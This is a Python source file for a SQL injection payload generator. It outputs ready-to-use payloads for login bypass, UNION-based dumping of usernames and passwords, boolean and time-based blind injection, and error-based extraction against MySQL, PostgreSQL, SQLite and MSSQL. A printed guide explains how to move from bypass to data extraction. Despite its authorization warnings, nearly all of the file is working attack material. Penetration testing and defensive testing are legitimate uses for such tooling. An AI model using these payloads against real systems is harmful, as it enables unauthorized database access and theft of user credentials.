"""
SQL Injection Payload Generator
Generates various SQL injection payloads for testing.

⚠️ USE ONLY ON AUTHORIZED SYSTEMS ⚠️
"""

from typing import List, Dict
from enum import Enum


class InjectionType(Enum):
    """Types of SQL injection attacks."""
    CLASSIC = "classic"
    BLIND = "blind"
    TIME_BASED = "time_based"
    UNION_BASED = "union_based"
    ERROR_BASED = "error_based"
    AUTHENTICATION_BYPASS = "authentication_bypass"
    DATA_EXFILTRATION = "data_exfiltration"


class DatabaseType(Enum):
    """Supported database types."""
    MYSQL = "mysql"
    POSTGRESQL = "postgresql"
    SQLITE = "sqlite"
    MSSQL = "mssql"
    ORACLE = "oracle"


class PayloadGenerator:
    """
    Generates SQL injection payloads for testing.

    Use only on systems you own or have explicit permission to test!
    """

    def __init__(self, db_type: DatabaseType = DatabaseType.MYSQL):
        self.db_type = db_type

    def generate_authentication_bypass_payloads(self) -> List[Dict[str, str]]:
        """Generate payloads for authentication bypass."""
        payloads = [
            # Classic OR-based bypasses
            {"payload": "admin' OR '1'='1", "description": "Classic OR bypass", "context": "string"},
            {"payload": "admin' OR '1'='1' --", "description": "OR bypass with comment", "context": "string"},
            {"payload": "admin' OR '1'='1' /*", "description": "OR bypass with comment (MySQL)", "context": "string"},
            {"payload": "admin' OR 1=1 --", "description": "OR numeric bypass", "context": "string"},
            {"payload": "' OR '1'='1", "description": "Simple OR bypass", "context": "string"},
            {"payload": "' OR 1=1 --", "description": "Simple numeric OR bypass", "context": "string"},
            {"payload": "admin'--", "description": "Comment out password check", "context": "string"},
            {"payload": "admin' #", "description": "Comment out (MySQL)", "context": "string"},

            # AND-based variations
            {"payload": "admin' AND '1'='1", "description": "AND bypass", "context": "string"},
            {"payload": "' OR 'a'='a", "description": "Letter comparison bypass", "context": "string"},
            {"payload": "' OR ''='", "description": "Empty string bypass", "context": "string"},

            # Advanced bypasses
            {"payload": "admin') OR ('1'='1", "description": "Bypass with parentheses", "context": "string"},
            {"payload": "admin') OR ('1'='1' --", "description": "Bypass with parentheses and comment", "context": "string"},
            {"payload": "1' OR '1' = '1", "description": "Spaced OR bypass", "context": "string"},
            {"payload": "1' OR '1' = '1' --", "description": "Spaced OR bypass with comment", "context": "string"},

            # Tautology-based
            {"payload": "anything' OR 'x'='x", "description": "Tautology bypass", "context": "string"},
            {"payload": "1' OR 2 > 1 --", "description": "Numeric comparison bypass", "context": "string"},

            # Boolean-based
            {"payload": "admin' OR 1=1#", "description": "Boolean bypass (MySQL)", "context": "string"},
            {"payload": "admin' OR 1=1;--", "description": "Boolean bypass with semicolon", "context": "string"},
        ]

        return payloads

    def generate_union_based_payloads(self, num_columns: int = 6) -> List[Dict[str, str]]:
        """Generate UNION-based injection payloads."""
        payloads = []

        # Column count detection
        for i in range(1, 11):
            nulls = ", ".join(["NULL"] * i)
            payloads.append({
                "payload": f"' UNION SELECT {nulls} --",
                "description": f"UNION with {i} columns",
                "context": "string"
            })
            payloads.append({
                "payload": f"1 UNION SELECT {nulls} --",
                "description": f"UNION with {i} columns (numeric)",
                "context": "numeric"
            })

        # Database-specific information extraction
        if self.db_type == DatabaseType.MYSQL:
            payloads.extend([
                {"payload": "' UNION SELECT NULL, @@version, NULL, NULL, NULL, NULL --", "description": "Extract MySQL version", "context": "string"},
                {"payload": "' UNION SELECT NULL, database(), NULL, NULL, NULL, NULL --", "description": "Extract database name", "context": "string"},
                {"payload": "' UNION SELECT NULL, user(), NULL, NULL, NULL, NULL --", "description": "Extract current user", "context": "string"},
                {"payload": "' UNION SELECT NULL, table_name, NULL, NULL, NULL, NULL FROM information_schema.tables --", "description": "List tables", "context": "string"},
                {"payload": "' UNION SELECT NULL, column_name, NULL, NULL, NULL, NULL FROM information_schema.columns WHERE table_name='users' --", "description": "List columns", "context": "string"},
            ])
        elif self.db_type == DatabaseType.POSTGRESQL:
            payloads.extend([
                {"payload": "' UNION SELECT NULL, version(), NULL, NULL, NULL, NULL --", "description": "Extract PostgreSQL version", "context": "string"},
                {"payload": "' UNION SELECT NULL, current_database(), NULL, NULL, NULL, NULL --", "description": "Extract database name", "context": "string"},
                {"payload": "' UNION SELECT NULL, current_user, NULL, NULL, NULL, NULL --", "description": "Extract current user", "context": "string"},
            ])
        elif self.db_type == DatabaseType.SQLITE:
            payloads.extend([
                {"payload": "' UNION SELECT NULL, sqlite_version(), NULL, NULL, NULL, NULL --", "description": "Extract SQLite version", "context": "string"},
                {"payload": "' UNION SELECT NULL, sql, NULL, NULL, NULL, NULL FROM sqlite_master WHERE type='table' --", "description": "List table schemas", "context": "string"},
            ])

        # Data exfiltration
        payloads.extend([
            {"payload": f"' UNION SELECT NULL, username, password, email, NULL, NULL FROM users --", "description": "Extract user credentials", "context": "string"},
            {"payload": f"-1 UNION SELECT NULL, username, password, email, NULL, NULL FROM users --", "description": "Extract user credentials (negative ID)", "context": "numeric"},
            {"payload": f"' UNION SELECT NULL, GROUP_CONCAT(username,':',password), NULL, NULL, NULL, NULL FROM users --", "description": "Concatenate all credentials", "context": "string"},
        ])

        return payloads

    def generate_blind_sqli_payloads(self) -> List[Dict[str, str]]:
        """Generate blind SQL injection payloads."""
        payloads = [
            # Boolean-based blind injection
            {"payload": "' AND '1'='1", "description": "True condition", "context": "string"},
            {"payload": "' AND '1'='2", "description": "False condition", "context": "string"},
            {"payload": "' AND 1=1 --", "description": "Numeric true condition", "context": "string"},
            {"payload": "' AND 1=2 --", "description": "Numeric false condition", "context": "string"},

            # Information extraction
            {"payload": "' AND LENGTH(database()) > 5 --", "description": "Check database name length", "context": "string"},
            {"payload": "' AND SUBSTR(database(), 1, 1) = 'a' --", "description": "Check first char of database name", "context": "string"},
            {"payload": "' AND (SELECT COUNT(*) FROM users) > 5 --", "description": "Check user count", "context": "string"},
            {"payload": "' AND (SELECT LENGTH(password) FROM users WHERE username='admin') > 5 --", "description": "Check password length", "context": "string"},
            {"payload": "' AND (SELECT SUBSTR(password,1,1) FROM users WHERE username='admin') = 'a' --", "description": "Extract password char", "context": "string"},

            # Existence checks
            {"payload": "' AND (SELECT 'x' FROM users LIMIT 1) = 'x' --", "description": "Check table exists", "context": "string"},
            {"payload": "' AND (SELECT username FROM users WHERE username='admin') = 'admin' --", "description": "Check specific user", "context": "string"},

            # Advanced blind techniques
            {"payload": "' AND ASCII(SUBSTR((SELECT password FROM users LIMIT 1),1,1)) > 100 --", "description": "ASCII comparison", "context": "string"},
            {"payload": "' AND ORD(MID((SELECT password FROM users LIMIT 1),1,1)) > 100 --", "description": "ORD comparison (MySQL)", "context": "string"},
        ]

        return payloads

    def generate_time_based_payloads(self) -> List[Dict[str, str]]:
        """Generate time-based blind injection payloads."""
        payloads = []

        if self.db_type == DatabaseType.MYSQL:
            payloads.extend([
                {"payload": "' AND SLEEP(5) --", "description": "5-second delay", "context": "string"},
                {"payload": "' AND IF(1=1, SLEEP(5), 0) --", "description": "Conditional delay (true)", "context": "string"},
                {"payload": "' AND IF(1=2, SLEEP(5), 0) --", "description": "Conditional delay (false)", "context": "string"},
                {"payload": "' AND IF(LENGTH(database())>5, SLEEP(5), 0) --", "description": "Delay if DB name > 5 chars", "context": "string"},
                {"payload": "' AND IF(SUBSTR(database(),1,1)='a', SLEEP(5), 0) --", "description": "Delay if first char is 'a'", "context": "string"},
                {"payload": "1 AND SLEEP(5)", "description": "Numeric context delay", "context": "numeric"},
            ])
        elif self.db_type == DatabaseType.POSTGRESQL:
            payloads.extend([
                {"payload": "'; SELECT pg_sleep(5) --", "description": "5-second delay", "context": "string"},
                {"payload": "' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END) IS NULL --", "description": "Conditional delay", "context": "string"},
                {"payload": "' AND (SELECT CASE WHEN (LENGTH(current_database())>5) THEN pg_sleep(5) END) IS NULL --", "description": "Conditional DB length check", "context": "string"},
            ])
        elif self.db_type == DatabaseType.MSSQL:
            payloads.extend([
                {"payload": "'; WAITFOR DELAY '00:00:05' --", "description": "5-second delay", "context": "string"},
                {"payload": "' AND IF(1=1, WAITFOR DELAY '00:00:05', 0) --", "description": "Conditional delay", "context": "string"},
            ])

        return payloads

    def generate_error_based_payloads(self) -> List[Dict[str, str]]:
        """Generate error-based injection payloads."""
        payloads = []

        if self.db_type == DatabaseType.MYSQL:
            payloads.extend([
                {"payload": "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT @@version), 0x7e)) --", "description": "Extract version via error", "context": "string"},
                {"payload": "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT username FROM users LIMIT 1), 0x7e)) --", "description": "Extract username via error", "context": "string"},
                {"payload": "' AND UPDATEXML(1, CONCAT(0x7e, (SELECT @@version), 0x7e), 1) --", "description": "UPDATEXML error extraction", "context": "string"},
                {"payload": "' AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT((SELECT username FROM users LIMIT 1), FLOOR(RAND()*2)) x FROM information_schema.tables GROUP BY x) y) --", "description": "Double query error", "context": "string"},
            ])
        elif self.db_type == DatabaseType.POSTGRESQL:
            payloads.extend([
                {"payload": "' AND 1=CAST((SELECT version()) AS INTEGER) --", "description": "Type casting error", "context": "string"},
                {"payload": "' AND 1=CAST((SELECT username FROM users LIMIT 1) AS INTEGER) --", "description": "Extract data via cast error", "context": "string"},
            ])
        elif self.db_type == DatabaseType.MSSQL:
            payloads.extend([
                {"payload": "' AND 1=CONVERT(INT, (SELECT @@version)) --", "description": "Convert error extraction", "context": "string"},
                {"payload": "' AND 1=CONVERT(INT, (SELECT TOP 1 username FROM users)) --", "description": "Extract username via error", "context": "string"},
            ])

        return payloads

    def generate_all_payloads(self) -> Dict[str, List[Dict[str, str]]]:
        """Generate all types of payloads."""
        return {
            "authentication_bypass": self.generate_authentication_bypass_payloads(),
            "union_based": self.generate_union_based_payloads(),
            "blind_sqli": self.generate_blind_sqli_payloads(),
            "time_based": self.generate_time_based_payloads(),
            "error_based": self.generate_error_based_payloads(),
        }

    def get_payload_count(self) -> int:
        """Get total number of payloads."""
        all_payloads = self.generate_all_payloads()
        return sum(len(payloads) for payloads in all_payloads.values())


def main():
    """Demonstrate payload generation."""
    print("\n" + "="*70)
    print("SQL INJECTION PAYLOAD GENERATOR")
    print("="*70)

    print("\n⚠️  USE ONLY ON AUTHORIZED SYSTEMS ⚠️")
    print("\nGenerating payloads for MySQL database...")

    generator = PayloadGenerator(DatabaseType.MYSQL)
    all_payloads = generator.generate_all_payloads()

    for category, payloads in all_payloads.items():
        print(f"\n[{category.upper().replace('_', ' ')}]")
        print("-" * 70)
        print(f"Total payloads: {len(payloads)}\n")

        # Show first 5 payloads from each category
        for i, payload_info in enumerate(payloads[:5], 1):
            print(f"  {i}. {payload_info['description']}")
            print(f"     Payload: {payload_info['payload']}")
            print(f"     Context: {payload_info['context']}")
            print()

        if len(payloads) > 5:
            print(f"     ... and {len(payloads) - 5} more payloads\n")

    print(f"\nTotal payloads generated: {generator.get_payload_count()}")

    print("\n" + "="*70)
    print("PAYLOAD USAGE GUIDELINES")
    print("="*70)
    print("""
  1. Authorization Required:
     - Only test systems you own or have explicit written permission
     - Unauthorized testing is illegal and unethical

  2. Testing Approach:
     - Start with authentication bypass payloads
     - Progress to union-based for data extraction
     - Use blind/time-based when no output is visible
     - Try error-based if errors are displayed

  3. Context Matters:
     - String context: Use quotes (')
     - Numeric context: Use without quotes
     - Adjust based on query structure

  4. Database-Specific:
     - MySQL: Use #, --, /* */ for comments
     - PostgreSQL: Use --, /* */
     - MSSQL: Use --, /* */
     - SQLite: Use --, /* */

  5. Responsible Testing:
     - Don't cause damage (avoid DROP, DELETE)
     - Limit data extraction
     - Document findings responsibly
     - Follow disclosure guidelines

  6. Prevention Testing:
     - Test your own applications
     - Verify parameterized queries work
     - Check input validation
     - Ensure errors don't leak data
    """)

    print("\n" + "="*70)


if __name__ == "__main__":
    main()
